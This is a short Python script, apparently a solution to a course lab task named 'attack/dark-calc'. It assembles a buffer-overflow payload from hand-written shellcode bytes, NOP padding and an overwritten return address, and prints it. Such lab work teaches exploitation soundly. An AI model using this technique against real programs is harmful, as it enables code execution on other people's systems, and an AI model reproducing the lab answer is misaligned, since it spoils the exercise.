#!/usr/bin/env python3
"""Task 2: build the payload for attack/dark-calc.

TODO: replace the empty payload with the bytes required by the lab.
"""
import sys
from struct import pack
BUF = 0x721000800fd0

shellcode  = bytes.fromhex("68 80 18 40 00") 
shellcode += bytes.fromhex("68 87 1a 40 00") 
shellcode += bytes.fromhex("bf 04 00 00 00") 
shellcode += bytes.fromhex("c3")
payload  = shellcode
payload += b"\x90" * 8    
payload += pack("<Q", BUF)
payload += b"\n"

sys.stdout.buffer.write(payload)
